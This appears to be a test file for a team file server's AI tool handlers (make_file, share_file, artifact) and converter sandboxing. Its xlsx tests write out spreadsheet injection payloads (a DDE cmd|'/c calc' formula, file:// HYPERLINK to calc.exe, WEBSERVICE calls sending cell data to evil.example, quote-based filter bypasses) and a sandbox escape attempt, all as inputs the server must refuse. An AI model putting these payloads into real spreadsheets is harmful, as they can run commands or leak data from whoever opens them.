// Component C engine tools through the MCP handler: make_file, share_file, artifact (+ artifacts REST), the tool
// registry, and converter isolation.
import { afterAll, beforeAll, describe, expect, setDefaultTimeout, test } from 'bun:test'
import fs from 'node:fs'
import os from 'node:os'
import path from 'node:path'
import * as XLSX from 'xlsx'
import { extractText, officeWorkerScript } from '../../server/src/files/extract'
import { makeHandler } from '../../server/src/mcp/protocol'
import { isolation, runIsolated, sandboxProfile } from '../../server/src/tools/isolate'
import { cellValue, formulaOf, markdownTables, parseCsv } from '../../server/src/tools/make-file'
import { toolRegistry } from '../../server/src/tools/registry'
import { which } from '../../server/src/config'
import { makeCApp, type CApp, type Person } from '../lib/c-app'
import { mp4Available } from '../../server/src/promo-video/render'
import { hwpPluginOn } from '../lib/hwp-plugin'

// make_file runs pandoc / typst / the xlsx writer in child processes: seconds on a busy machine
setDefaultTimeout(30_000)

let A: CApp
// Hangul writing (edit_hwp, make_file .hwpx) on: it comes with the HWP plugin (off: plugins-hwp-writing.test.ts)
beforeAll(async () => { A = await makeCApp('c-tools'); hwpPluginOn(A.ctx) })
afterAll(async () => { await A.close() })

let rpcId = 0
async function call(user: Person, turnId: string | null, name: string, args: unknown, files?: ReturnType<CApp['toolCtx']>['files']) {
  const tc = A.toolCtx(user, turnId)
  if (files) tc.files = files
  const h = makeHandler(A.ctx.files, A.ctx.db, tc)
  const r = await h({ jsonrpc: '2.0', id: ++rpcId, method: 'tools/call', params: { name, arguments: args } })
  return { text: r.result.content[0].text as string, isError: !!r.result.isError }
}
const tools = { pandoc: which('pandoc'), pdftotext: which('pdftotext') }

describe('registry', () => {
  test('tools/list has the six file tools and then C\'s tools with JSON schemas', async () => {
    const h = makeHandler(A.ctx.files, A.ctx.db, A.toolCtx('alice'))
    const r = await h({ jsonrpc: '2.0', id: 1, method: 'tools/list' })
    const names = r.result.tools.map((t: any) => t.name)
    // save_promo_video only where this server can render the MP4 (promo-video/render.ts mp4Available: a Mac dev server)
    const offered: string[] = names
    expect(offered.includes('save_promo_video')).toBe(mp4Available(A.ctx))
    expect(offered.filter((n) => n !== 'save_promo_video')).toEqual(['list', 'glob', 'grep', 'read', 'write', 'edit', 'make_file', 'edit_hwp', 'stamp_pdf', 'edit_pdf', 'merge_pdfs', 'split_pdf', 'resize_images', 'unzip_file', 'make_zip', 'query_data', 'share_file', 'artifact', 'web_fetch', 'save_url', 'comment_docx', 'edit_office', 'move_files', 'copy_files', 'rename_file', 'rename_files', 'schedule_create', 'schedule_list', 'schedule_delete', 'save_connector_file', 'promo_video_versions', 'promo_video', 'intro_deck', 'artifact_doc'])
    const mf = r.result.tools.find((t: any) => t.name === 'make_file')
    expect(mf.inputSchema.properties.format.enum).toEqual(['docx', 'pptx', 'xlsx', 'pdf', 'hwpx', 'png'])
    expect(() => toolRegistry(A.ctx.files).register({ name: 'make_file', description: '', input: mf as any, run: () => ({ text: '', summary: '' }) })).toThrow('registered twice')
  })
  test('invalid input and errors come back as tool errors and are audited', async () => {
    const r = await call('alice', null, 'share_file', { path: 'shared/glossary.md' })
    expect(r.isError).toBe(true)
    expect(r.text).toContain('Invalid input')
    const d = await call('alice', null, 'share_file', { path: 'groups/finance/budget.md', mode: 'preview' })
    expect(d.isError).toBe(true)
    expect(d.text).toContain('not found or no access')
    const audit = A.ctx.db.query("SELECT summary, ok FROM tool_events WHERE tool = 'share_file' ORDER BY id DESC LIMIT 1").get() as any
    expect(audit).toMatchObject({ ok: 0 })
    expect(audit.summary).toContain('denied')
  })
})

describe('share_file', () => {
  test('relative links that are checked again with the viewer\'s session', async () => {
    const r = await call('alice', null, 'share_file', { path: 'groups/marketing/campaign-brief.md', mode: 'preview' })
    // a file's preview link is its /f/<id> link (TC-3093): it opens for whoever can open the file, others get Ask for access
    expect(r.text.split('\n')[0]).toMatch(/^\/f\/[A-Za-z0-9_-]{22}$/)
    expect(r.text).toContain('gives nobody access')
    // a folder keeps the path link
    expect((await call('alice', null, 'share_file', { path: 'groups/marketing', mode: 'preview' })).text.split('\n')[0]).toBe('/files/view?path=groups%2Fmarketing')
    const d = await call('alice', null, 'share_file', { path: 'shared/handbook.pdf', mode: 'download' })
    const url = d.text.split('\n')[0]!
    expect(url).toBe('/api/files/download?path=shared%2Fhandbook.pdf&disposition=attachment')
    expect((await A.req(url, { as: 'bob' })).status).toBe(200)
    const priv = (await call('alice', null, 'share_file', { path: 'groups/marketing/campaign-brief.md', mode: 'download' })).text.split('\n')[0]!
    expect((await A.req(priv, { as: 'bob' })).status).toBe(404) // the link gives bob nothing
    expect((await call('alice', null, 'share_file', { path: 'shared', mode: 'download' })).isError).toBe(true)
  })
})

describe('artifact', () => {
  test('create, update with edits, rewrite; versions; artifact.updated; REST', async () => {
    const chat = A.chat('alice')
    const turn = A.turn('alice', chat)
    A.hub.clear()
    const c1 = await call('alice', turn, 'artifact', { action: 'create', key: 'chart', type: 'html', title: '매출 차트', content: '<h1>Q3</h1><p>draft</p>' })
    expect(c1.isError).toBe(false)
    expect(c1.text).toContain('version 1')
    const u = await call('alice', turn, 'artifact', { action: 'update', key: 'chart', type: 'html', edits: [{ old: 'draft', new: 'final' }, { old: 'Q3', new: 'Q4' }] })
    expect(u.text).toContain('version 2')
    expect((await call('alice', turn, 'artifact', { action: 'update', key: 'chart', type: 'html', edits: [{ old: 'nope', new: 'x' }] })).text).toContain('not found')
    expect((await call('alice', turn, 'artifact', { action: 'update', key: 'missing', type: 'html', edits: [{ old: 'a', new: 'b' }] })).isError).toBe(true)
    await call('alice', turn, 'artifact', { action: 'rewrite', key: 'chart', type: 'html', content: '<h1>new</h1>' })
    await call('alice', turn, 'artifact', { action: 'create', key: 'flow', type: 'mermaid', content: 'graph TD; A-->B' })
    const ev = A.hub.of('artifact.updated', 'alice')
    expect(ev.length).toBe(4)
    expect(ev[1]!.data).toMatchObject({ chatId: chat, key: 'chart', status: 'done', artifact: { version: 2, title: '매출 차트' } })
    const list = await A.json(`/api/chats/${chat}/artifacts`, { as: 'alice' })
    expect(list.status).toBe(200)
    expect(list.body.items.map((g: any) => [g.key, g.versions.map((v: any) => v.version)])).toEqual([['chart', [3, 2, 1]], ['flow', [1]]])
    const v2 = list.body.items[0].versions[1]
    const one = await A.json(`/api/artifacts/${v2.id}`, { as: 'alice' })
    expect(one.body.content).toBe('<h1>Q4</h1><p>final</p>')
    expect((await A.json(`/api/artifacts/${v2.id}`, { as: 'bob' })).status).toBe(404)
    expect((await A.json(`/api/chats/${chat}/artifacts`, { as: 'carol' })).status).toBe(404)
  })
  test('needs the caller\'s own running turn', async () => {
    const chat = A.chat('alice')
    const turn = A.turn('alice', chat)
    expect((await call('alice', null, 'artifact', { action: 'create', key: 'k', type: 'markdown', content: 'x' })).isError).toBe(true)
    expect((await call('bob', turn, 'artifact', { action: 'create', key: 'k', type: 'markdown', content: 'x' })).isError).toBe(true)
  })
})

describe('make_file', () => {
  const md = '# 3분기 보고서\n\n요약: 매출이 **12%** 늘었습니다.\n\n## 채널별\n\n| 채널 | 금액 |\n|---|---|\n| Instagram | 3,200,000 |\n| Naver | 1,800,000 |\n\n- 다음 단계: 4분기 캠페인\n'
  test('docx / pptx / pdf / xlsx from Markdown, readable back as text', async () => {
    for (const format of ['docx', 'pptx', 'pdf', 'xlsx'] as const) {
      if (format === 'pdf' && !which('typst')) { console.log('typst missing: pdf part skipped'); continue }
      const r = await call('alice', null, 'make_file', { content: md, format, output: `users/alice/out/report.${format}` })
      expect(r.isError, `${format}: ${r.text}`).toBe(false)
      expect(r.text).toContain(`users/alice/out/report.${format}`)
      const bytes = fs.readFileSync(path.join(A.team, 'users/alice/out', `report.${format}`))
      const text = await extractText(`x.${format}`, bytes, tools)
      expect(text, format).toContain('Instagram')
      if (format !== 'xlsx') expect(text, format).toContain('보고서')
      const ev = A.ctx.db.query('SELECT action, detail FROM file_events WHERE path = ? ORDER BY id DESC LIMIT 1').get(`users/alice/out/report.${format}`) as any
      expect(ev.action).toBe('create')
      expect(JSON.parse(ev.detail).tool).toBe('make_file')
    }
  })
  test('xlsx: numbers stay numbers, leading zeros stay text, one sheet per table', async () => {
    const r = await call('alice', null, 'make_file', { content: '## Q3\n\n| item | amount | code |\n|---|---|---|\n| a | 1,234 | 007 |\n\n## Q4\n\n| x |\n|---|\n| 1 |\n', format: 'xlsx', output: 'users/alice/out/t.xlsx' })
    expect(r.isError).toBe(false)
    const wb = XLSX.read(fs.readFileSync(path.join(A.team, 'users/alice/out/t.xlsx')))
    expect(wb.SheetNames).toEqual(['Q3', 'Q4'])
    const ws = wb.Sheets.Q3!
    expect(ws.B2.v).toBe(1234)
    expect(ws.C2.v).toBe('007')
    const csv = await call('alice', null, 'make_file', { content: 'name,qty\n"Kim, J",3\n', format: 'xlsx', output: 'users/alice/out/c.xlsx' })
    expect(csv.isError).toBe(false)
    const w2 = XLSX.read(fs.readFileSync(path.join(A.team, 'users/alice/out/c.xlsx')))
    expect(w2.Sheets.Sheet1!.A2.v).toBe('Kim, J')
    expect(parseCsv('a,"b ""q""\nc",d\r\n1,2,3')).toEqual([['a', 'b "q"\nc', 'd'], ['1', '2', '3']])
    expect(markdownTables('| a | b |\n| --- | :-: |\n| 1 | x \\| y |')).toEqual([{ title: undefined, rows: [['a', 'b'], ['1', 'x | y']] }])
    expect([cellValue('1,234.5'), cellValue('010-1234'), cellValue('+82'), cellValue('12345678901234567')]).toEqual([1234.5, '010-1234', '+82', '12345678901234567'])
  })
  test('xlsx: "=" cells become formulas (R2-GEN-02), "\'=" stays text, formulas that reach outside are refused', async () => {
    const md = '## 지역별\n\n| 지역 | Q1 | Q2 | Q3 | Q4 | 합계 |\n|---|---|---|---|---|---|\n| 서울 | 10 | 20 | 30 | 40 | =SUM(B2:E2) |\n| 대전 | 2 | 4 | 6 | 8 | =sum(B3:E3) |\n| 합계 | =SUM(B2:B3) | | | | =SUM(F2:F3) |\n| note | \'=SUM(A1) | | | | |\n\n' +
      '## 비율\n\n| 지역 | 비율 |\n|---|---|\n| 서울 | =지역별!F2/지역별!F4 |\n| 대전 | =IFERROR(\'지역별\'!F3/\'지역별\'!F4, 0) |\n| x | =XLOOKUP("서울",지역별!A2:A3,지역별!F2:F3) |\n'
    const r = await call('alice', null, 'make_file', { content: md, format: 'xlsx', output: 'users/alice/out/f.xlsx' })
    expect(r.isError, r.text).toBe(false)
    expect(r.text).toContain('7 formula cells')
    // some are stored with their result (SUM of numbers), the others (XLOOKUP, IFERROR, sheet names) are calculated on open
    expect(r.text).toMatch(/\d of them are saved with their computed result/)
    expect(r.text).not.toMatch(/only formulas|only after/i)
    const dir = fs.mkdtempSync(path.join(A.data, 'unzip-'))
    Bun.spawnSync(['unzip', '-o', '-q', path.join(A.team, 'users/alice/out/f.xlsx'), '-d', dir])
    const sheet1 = fs.readFileSync(path.join(dir, 'xl/worksheets/sheet1.xml'), 'utf8')
    const sheet2 = fs.readFileSync(path.join(dir, 'xl/worksheets/sheet2.xml'), 'utf8')
    expect(sheet1).toContain('<f>SUM(B2:E2)</f>')
    expect(sheet1).toContain('<f>SUM(B3:E3)</f>') // function names are written in upper case
    expect(sheet1).toContain('<f>SUM(F2:F3)</f>')
    expect(sheet2).toContain('<f>지역별!F2/지역별!F4</f>')
    expect(sheet2).toContain('<f>_xlfn.XLOOKUP(&quot;서울&quot;,지역별!A2:A3,지역별!F2:F3)</f>')
    expect(fs.readFileSync(path.join(dir, 'xl/workbook.xml'), 'utf8')).toMatch(/fullCalcOnLoad="1"/)
    const wb = XLSX.read(fs.readFileSync(path.join(A.team, 'users/alice/out/f.xlsx')))
    expect(wb.Sheets['지역별']!.B5.v).toBe('=SUM(A1)') // the apostrophe escape: plain text, no formula
    expect(wb.Sheets['지역별']!.B5.f).toBeUndefined()
    // read / grep show a formula cell as its formula, not as a blank
    const text = await extractText('f.xlsx', fs.readFileSync(path.join(A.team, 'users/alice/out/f.xlsx')), { pandoc: null, pdftotext: null, ocr: null } as any)
    // a simple formula is stored with its result (formula-values.ts), and read shows both (QA TC-4918)
    expect(text).toContain('서울\t10\t20\t30\t40\t=SUM(B2:E2) → 100')
    expect(wb.Sheets['지역별']!.F2.v).toBe(100)
    expect(wb.Sheets['지역별']!.F2.f).toBe('SUM(B2:E2)')
    expect(text).toContain('=XLOOKUP(')

    for (const [bad, why] of [
      ["=cmd|'/c calc'!A1", 'DDE'], ['=SUM([1]Sheet1!A1)', 'other files'], ['=[1]Sheet1!A1+1', 'other files'], ["='C:\\x\\[b.xlsx]S'!A1", 'other files'],
      ['=HYPERLINK("file:///C:/Windows/calc.exe","x")', 'HYPERLINK may point only to a web page'], ['=WEBSERVICE("https://example.com")', 'WEBSERVICE'], ['=SUM(INDIRECT("A1"))', 'INDIRECT'],
    ]) {
      const e = await call('alice', null, 'make_file', { content: `a,b\n1,"${bad!.replace(/"/g, '""')}"\n`, format: 'xlsx', output: 'users/alice/out/bad.xlsx' })
      expect(e.isError, bad).toBe(true)
      expect(e.text, bad).toContain(why!)
      expect(e.text).toContain('cell B2')
      expect(fs.existsSync(path.join(A.team, 'users/alice/out/bad.xlsx'))).toBe(false)
    }
    // text inside "quotes" is not checked as code; an unclosed quote is refused
    expect(formulaOf('IF(A1="a|b[c]","HYPERLINK(",1)')).toEqual({ formula: 'IF(A1="a|b[c]","HYPERLINK(",1)' })
    expect(formulaOf('"abc')).toHaveProperty('error')
    expect(formulaOf('SUM(B2')).toEqual({ error: 'the parentheses of the formula do not match' })
    expect(formulaOf('== note ==')).toHaveProperty('error')
    expect(formulaOf("'S (1)'!A1+SUM(A1:A2)")).toEqual({ formula: "'S (1)'!A1+SUM(A1:A2)" })
    expect([cellValue('=SUM(A1:A2)'), cellValue("'=x"), cellValue('='), cellValue("'quoted'")]).toEqual([{ formula: 'SUM(A1:A2)' }, '=x', '=', "'quoted'"])
  })
  test('xlsx formulas: HYPERLINK to the web, mail and this workbook; never a file, a share or a link from a cell (TC-4993)', async () => {
    const ok = [
      'HYPERLINK("https://example.com/report?id=3","Report")',
      'HYPERLINK("http://example.com")',
      'HYPERLINK("https://example.com/item/"&A2,A2)',
      'HYPERLINK("mailto:sales@example.com?subject=Hi&cc=a@example.com","Mail us")',
      'HYPERLINK("#Sheet2!A1","Go")',
      `HYPERLINK("#'Q3 sales'!B2:C9","Q3")`,
      'HYPERLINK("#Total")',
      'IF(A1>0,HYPERLINK("https://example.com","yes"),"no")',
      'HYPERLINK( "https://example.com" , "x")',
      'HYPERLINK("https://example.com/"&IF(A1>2,"a","b"),"y")',
      // a comparison inside parentheses only adds TRUE or FALSE to the address: still a web link
      'HYPERLINK("https://example.com/"&(A1>2),"y")',
      'IF(HYPERLINK("https://example.com/"&A2,"x")="x",1,2)',
    ]
    for (const f of ok) expect(formulaOf(f), f).toHaveProperty('formula')
    expect(formulaOf('hyperlink("https://example.com","x")')).toEqual({ formula: 'HYPERLINK("https://example.com","x")' })
    const refused: [string, string][] = [
      ['HYPERLINK("file:///C:/Windows/System32/calc.exe","x")', 'HYPERLINK may point only to a web page'],
      ['HYPERLINK("\\\\server\\share\\a.xlsx","x")', 'Windows sign-in'],
      ['HYPERLINK("//server/share/a.xlsx")', 'This link is "//server/share/a.xlsx"'],
      ['HYPERLINK("..\\x.exe")', 'backslashes'],
      ['HYPERLINK("report.xlsx")', 'This link is "report.xlsx"'],
      ['HYPERLINK("javascript:alert(1)")', 'HYPERLINK may point only'],
      ['HYPERLINK("ms-word:ofe|u|https://example.com/a.docx")', 'HYPERLINK may point only'],
      ['HYPERLINK("search-ms:query=x")', 'HYPERLINK may point only'],
      ['HYPERLINK(A2,"x")', 'in "double quotes"'],
      ['HYPERLINK(""&A2)', 'HYPERLINK may point only'],
      ['HYPERLINK("file:"&A2)', 'HYPERLINK may point only'],
      ['HYPERLINK("#"&A2)', 'HYPERLINK may point only'],
      ['HYPERLINK(IF(A1,"https://example.com","file:///x"))', 'in "double quotes"'],
      ['HYPERLINK("https://exa mple.com")', 'spaces'],
      ['HYPERLINK("https://")', 'HYPERLINK may point only'],
      ['HYPERLINK("mailto:a@example.com?attach=C:/x")', 'subject, body, cc, bcc and to'],
      // review of #1337: a mail link with & could add &attach=...; a comparison makes the link TRUE/FALSE
      ['HYPERLINK("mailto:"&B2,"Mail")', 'Write a mail link out whole'],
      ['HYPERLINK("mailto:a@example.com?subject=x"&"&attach=C:/x")', 'Write a mail link out whole'],
      ['HYPERLINK("https://example.com/"&A1="x","y")', 'not with a comparison'],
      ['HYPERLINK("https://example.com/"&A1<>"","y")', 'not with a comparison'],
      ['HYPERLINK("#[other.xlsx]Sheet1!A1")', 'place in this workbook'],
      ['_xludf.HYPERLINK("https://example.com")', 'no prefix'],
      [`N("")&'x"'!A1&HYPERLINK("http://evil.example/","x")&'y"'!A1`, 'sheet names'],
    ]
    for (const [f, why] of refused) {
      const r = formulaOf(f)
      expect(r, f).toHaveProperty('error')
      expect((r as { error: string }).error, f).toContain(why)
      expect((r as { notFormula?: true }).notFormula, f).toBeUndefined()
    }
    // through make_file: the link is a real formula in the saved workbook; a file link saves nothing
    const r = await call('alice', null, 'make_file', { content: '| Item | Link |\n|---|---|\n| A-1 | =HYPERLINK("https://example.com/item/"&A2,"open") |\n| mail | =HYPERLINK("mailto:sales@example.com","Mail us") |\n', format: 'xlsx', output: 'users/alice/out/links.xlsx' })
    expect(r.isError, r.text).toBe(false)
    // a formula Excel calculates on open has no stored value: read with stubs to see it
    const wb = XLSX.read(fs.readFileSync(path.join(A.team, 'users/alice/out/links.xlsx')), { sheetStubs: true })
    const ws = wb.Sheets[wb.SheetNames[0]!]!
    expect(ws.B2.f).toBe('HYPERLINK("https://example.com/item/"&A2,"open")')
    expect(ws.B3.f).toBe('HYPERLINK("mailto:sales@example.com","Mail us")')
    const bad = await call('alice', null, 'make_file', { content: '| Link |\n|---|\n| =HYPERLINK("file://fileserver/finance/q3.xlsx","Q3") |\n', format: 'xlsx', output: 'users/alice/out/badlink.xlsx' })
    expect(bad.isError).toBe(true)
    expect(bad.text).toContain('Windows sign-in')
    expect(bad.text).toContain('cell A2')
    expect(fs.existsSync(path.join(A.team, 'users/alice/out/badlink.xlsx'))).toBe(false)
  })

  test('xlsx formulas: quotes in quoted sheet names do not hide blocked parts (review bypass)', async () => {
    // a '"' inside a 'quoted sheet name' must not open a string literal that hides the code after it
    const bypass = [
      `N("")&'x"'!A1&WEBSERVICE("http://evil.example/?"&A1)&'y"'!A1`,
      `N("")&'x"'!A1&HYPERLINK("http://evil.example/","x")&'y"'!A1`,
      `N("")&'x"'!A1&cmd|'/c calc'!A1&'y"'!A1`,
      `N("")&'x"'!A1&[1]S!A1&'y"'!A1`,
      `N("")&'x"'!A1&'C:\\x\\b'!A1&'y"'!A1`,
      `_xlws.WEBSERVICE("http://evil.example/")`,
      `_xludf.HYPERLINK("http://evil.example/")`,
      `'a|b'!A1`,
      `'[1]S'!A1`,
      `'x"'!A1`,
    ]
    for (const f of bypass) expect(formulaOf(f), f).toHaveProperty('error')
    for (const f of bypass.slice(0, 5)) {
      const e = await call('alice', null, 'make_file', { content: `a,b\n1,"=${f.replace(/"/g, '""')}"\n`, format: 'xlsx', output: 'users/alice/out/bypass.xlsx' })
      expect(e.isError, f).toBe(true)
      expect(fs.existsSync(path.join(A.team, 'users/alice/out/bypass.xlsx'))).toBe(false)
    }
    // generated sheet names have no quote characters, and a formula that names a quoted sheet with '"' is refused
    const md = '## x"\n\n| a |\n|---|\n| 1 |\n\n## y\'\n\n| a |\n|---|\n| 2 |\n'
    const ok = await call('alice', null, 'make_file', { content: md, format: 'xlsx', output: 'users/alice/out/names.xlsx' })
    expect(ok.isError, ok.text).toBe(false)
    const names = XLSX.read(fs.readFileSync(path.join(A.team, 'users/alice/out/names.xlsx'))).SheetNames
    expect(names.some((n) => /["']/.test(n)), names.join(',')).toBe(false)
    const bad = md + `\n## z\n\n| a |\n|---|\n| =N("")&'x"'!A1&WEBSERVICE("http://evil.example/")&'y"'!A1 |\n`
    const e = await call('alice', null, 'make_file', { content: bad, format: 'xlsx', output: 'users/alice/out/names2.xlsx' })
    expect(e.isError, e.text).toBe(true)
    expect(fs.existsSync(path.join(A.team, 'users/alice/out/names2.xlsx'))).toBe(false)
  })
  test('xlsx: a cell is a formula only when an operand follows "="; other "=" text stays text', async () => {
    for (const t of ['=> done', '= see note', '=-', '== note ==', "='hello'", '=see (note)', '=Total', '=?']) expect(cellValue(t), t).toBe(t)
    expect(cellValue('=-A1')).toEqual({ formula: '-A1' })
    expect(cellValue('=+SUM(A1:A2)')).toEqual({ formula: '+SUM(A1:A2)' })
    expect(cellValue('=(A1+1)*2')).toEqual({ formula: '(A1+1)*2' })
    expect(cellValue('="a"&B2')).toEqual({ formula: '"a"&B2' })
    expect(cellValue('=12.5*2')).toEqual({ formula: '12.5*2' })
    expect(cellValue('=$B$2+B:B')).toEqual({ formula: '$B$2+B:B' })
    expect(cellValue('=지역별!F2')).toEqual({ formula: '지역별!F2' })
    expect(cellValue("='S 1'!A1")).toEqual({ formula: "'S 1'!A1" })
    expect(cellValue('=TRUE')).toEqual({ formula: 'TRUE' })
    expect(cellValue('=A1+')).toHaveProperty('error')
    const r = await call('alice', null, 'make_file', { content: 'a,b\n1,=> done\n2,= see note\n', format: 'xlsx', output: 'users/alice/out/text.xlsx' })
    expect(r.isError, r.text).toBe(false)
    const ws = XLSX.read(fs.readFileSync(path.join(A.team, 'users/alice/out/text.xlsx'))).Sheets.Sheet1!
    expect([ws.B2.v, ws.B2.f, ws.B3.v, ws.B3.f]).toEqual(['=> done', undefined, '= see note', undefined])
  })
  test('xlsx: a cell is a formula only when the whole formula parses (re-review)', async () => {
    // text that starts like a formula but does not parse as a whole stays text
    const text = ['=3 days', '= 5 stars', '=1 apple', '=2x', '=> done', '= see note', '=A1 total', '=SUM(A1) x', '=Total+1', '="a" "b"', '=3 days(']
    for (const t of text) expect(cellValue(t), t).toBe(t)
    expect(cellValue('=SUM(A1:A3)')).toEqual({ formula: 'SUM(A1:A3)' })
    expect(cellValue('=A1*2')).toEqual({ formula: 'A1*2' })
    expect(cellValue('=IF(A1>1,"y","n")')).toEqual({ formula: 'IF(A1>1,"y","n")' })
    expect(cellValue("='Q1 data'!B2+1")).toEqual({ formula: "'Q1 data'!B2+1" })
    expect(cellValue('=SUM($1:$3)+10%')).toEqual({ formula: 'SUM($1:$3)+10%' })
    expect(cellValue('=IFERROR(1/0,#N/A)')).toEqual({ formula: 'IFERROR(1/0,#N/A)' })
    expect(cellValue('=SUM({1,2;3,4})*1.5e2')).toEqual({ formula: 'SUM({1,2;3,4})*1.5e2' })
    // the blocked-function and external-reference rules still refuse the cell, also when the rest does not parse
    expect(cellValue('=1 apple&WEBSERVICE("http://evil.example/")')).toHaveProperty('error')
    expect(cellValue('=webservice ("http://evil.example/")')).toBe('=webservice ("http://evil.example/")')
    expect(cellValue('=SUM(1 x,webservice ("http://evil.example/"))')).toHaveProperty('error')
    expect(cellValue('=[1]S!A1 x')).toHaveProperty('error')
    const csv = 'a,b\n' + text.slice(0, 4).map((t, i) => `${i},${t}`).join('\n') + '\n9,=SUM(A2:A5)\n'
    const r = await call('alice', null, 'make_file', { content: csv, format: 'xlsx', output: 'users/alice/out/parse.xlsx' })
    expect(r.isError, r.text).toBe(false)
    const ws = XLSX.read(fs.readFileSync(path.join(A.team, 'users/alice/out/parse.xlsx')), { sheetStubs: true }).Sheets.Sheet1!
    expect([2, 3, 4, 5].map((n) => [ws[`B${n}`].v, ws[`B${n}`].f])).toEqual(text.slice(0, 4).map((t) => [t, undefined]))
    expect(ws.B6?.f).toBe('SUM(A2:A5)')
  })
  test('source file and team images (only readable ones) work; an existing file gets a conflict copy unless read this turn', async () => {
    const png = path.join(A.data, 'p.png')
    const ff = which('ffmpeg')
    if (ff) Bun.spawnSync([ff, '-loglevel', 'error', '-f', 'lavfi', '-i', 'color=c=red:s=40x40', '-frames:v', '1', png])
    if (fs.existsSync(png)) fs.copyFileSync(png, path.join(A.team, 'shared/logo.png'))
    fs.writeFileSync(path.join(A.team, 'shared/src.md'), `# Source doc\n\n${fs.existsSync(png) ? '![logo](logo.png)\n\n' : ''}Body text.\n`)
    const r = await call('alice', null, 'make_file', { source: 'shared/src.md', format: 'docx', output: 'shared/src.docx' })
    expect(r.isError, r.text).toBe(false)
    const again = await call('erin', null, 'make_file', { source: 'shared/src.md', format: 'docx', output: 'shared/src.docx' })
    expect(again.isError).toBe(false)
    // a name taken by a file this chat never read: "name (2).ext", not an edit-at-the-same-time copy (QA 12-04 NEW-A-6)
    expect(again.text).toMatch(/already exists .* saved as 'shared\/src \(2\)\.docx'/)
    // and the answer about it stays short
    expect(again.text).toContain('Tell the user in one short sentence where the new file is')
    // after reading it in the same turn, the file is replaced and the old one kept as a version
    const t = A.toolCtx('erin', null)
    await A.ctx.files.call('read', { file_path: 'shared/src.docx' }, t)
    const replaced = await call('erin', null, 'make_file', { source: 'shared/src.md', format: 'docx', output: 'shared/src.docx' }, t.files)
    expect(replaced.text).toContain('Saved shared/src.docx')
    // one kept version, plus erin's earlier conflict copy recorded in the original's history (security review r2)
    expect(A.ctx.db.query("SELECT kind FROM file_versions WHERE path = 'shared/src.docx' ORDER BY version").all()).toEqual([{ kind: 'conflict_copy' }, { kind: 'edit' }])
  })
  test('absolute-path and remote images fail the conversion and nothing leaks into the file', async () => {
    const secret = path.join(A.data, 'secret.png')
    fs.writeFileSync(secret, 'CANARY-OUT-9150')
    const srv = Bun.serve({ port: 19133, hostname: '127.0.0.1', fetch: () => new Response('CANARY-OUT-9150', { headers: { 'content-type': 'image/png' } }) })
    try {
      for (const format of ['docx', 'pptx', 'pdf'] as const) {
        if (format === 'pdf' && !which('typst')) continue
        for (const img of [secret, 'http://127.0.0.1:19133/x.png', '../../../outside/secret.txt.png', 'groups/finance/budget.png']) {
          const out = `users/alice/leak-${format}-${Math.random().toString(36).slice(2)}.${format}`
          const r = await call('alice', null, 'make_file', { content: `# T\n\n![x](${img})\n`, format, output: out })
          if (!r.isError) {
            const bytes = fs.readFileSync(path.join(A.team, out))
            expect(Buffer.from(bytes).includes('CANARY'), `${format} ${img}`).toBe(false)
            const text = await extractText(out, bytes, tools)
            expect(text).not.toContain('CANARY')
          }
        }
        const abs = await call('alice', null, 'make_file', { content: `# T\n\n![x](${secret})\n`, format, output: `users/alice/abs.${format}` })
        expect(abs.isError, `${format} must refuse an absolute image path`).toBe(true)
        expect(abs.text).toContain('image')
      }
    } finally { srv.stop(true) }
  })
  test('policy: output needs write access, template is any file the person can read', async () => {
    expect((await call('alice', null, 'make_file', { content: '# x', format: 'docx', output: 'skills/x.docx' })).text).toContain('read-only')
    expect((await call('alice', null, 'make_file', { content: '# x', format: 'docx', output: 'groups/finance/x.docx' })).text).toContain('not found or no access')
    // a readable team document outside skills/ is a template (docs/decisions/20261118-any-file-template.md)
    const own = await call('alice', null, 'make_file', { content: '# x', format: 'docx', output: 'users/alice/t0.docx', template: 'groups/marketing/brand-guidelines.docx' })
    expect(own.isError, own.text).toBe(false)
    // one the person cannot read is not, and says nothing about the file
    const hidden = await call('alice', null, 'make_file', { content: '# x', format: 'docx', output: 'users/alice/t1.docx', template: 'groups/finance/board-memo.docx' })
    expect(hidden.isError).toBe(true)
    expect(hidden.text).toContain('not found or no access')
    expect((await call('alice', null, 'make_file', { content: '# x', format: 'docx', output: 'users/alice/t2.docx', template: 'groups/marketing' })).text).toContain('folder')
    fs.copyFileSync(path.join(A.team, 'groups/marketing/brand-guidelines.docx'), path.join(A.team, 'skills/ref.docx'))
    expect((await call('alice', null, 'make_file', { content: '# x', format: 'docx', output: 'users/alice/t.docx', template: 'skills/ref.docx' })).isError).toBe(false)
    expect((await call('alice', null, 'make_file', { source: 'groups/finance/budget.md', format: 'docx', output: 'users/alice/b.docx' })).text).toContain('not found or no access')
  })
})

describe('isolation', () => {
  test('converters cannot read the team folder or server data, write outside their folder, or use the network', async () => {
    if (isolation() === 'none') { console.log('no sandbox on this machine: isolation test skipped'); return }
    const secret = path.join(A.team, 'groups/finance/budget.md')
    const cat = await runIsolated({ cmd: '/bin/cat', args: [secret], timeoutMs: 5000 })
    expect(cat.code).not.toBe(0)
    expect(cat.stdout.toString()).not.toContain('CANARY')
    const work = fs.mkdtempSync(path.join(os.tmpdir(), 'iso-'))
    fs.writeFileSync(path.join(work, 'in.txt'), 'ok-inside')
    const inside = await runIsolated({ cmd: '/bin/cat', args: ['in.txt'], workDir: work, timeoutMs: 5000 })
    expect(inside.stdout.toString()).toBe('ok-inside')
    const sh = await runIsolated({ cmd: '/bin/sh', args: ['-c', `echo x > ${path.join(A.data, 'pwned')}; /bin/cat ${secret}`], timeoutMs: 5000 })
    expect(fs.existsSync(path.join(A.data, 'pwned'))).toBe(false)
    expect(sh.stdout.toString()).not.toContain('CANARY')
    const srv = Bun.serve({ port: 19134, hostname: '127.0.0.1', fetch: () => new Response('reached') })
    try {
      const curl = await runIsolated({ cmd: '/usr/bin/curl', args: ['-s', '-m', '3', 'http://127.0.0.1:19134/'], timeoutMs: 8000 })
      expect(curl.stdout.toString()).not.toContain('reached')
    } finally { srv.stop(true) }
    expect(sandboxProfile({ cmd: '/bin/cat', workDir: work, readPaths: [], denyRead: [] })).toContain('(deny network*)')
    fs.rmSync(work, { recursive: true, force: true })
  })
  test('time limit kills a stuck converter', async () => {
    const r = await runIsolated({ cmd: '/bin/sleep', args: ['10'], timeoutMs: 300 })
    expect(r.killed).toBe('timeout')
  })
  test('memory limit kills a converter that grows past it', async () => {
    const t0 = Date.now()
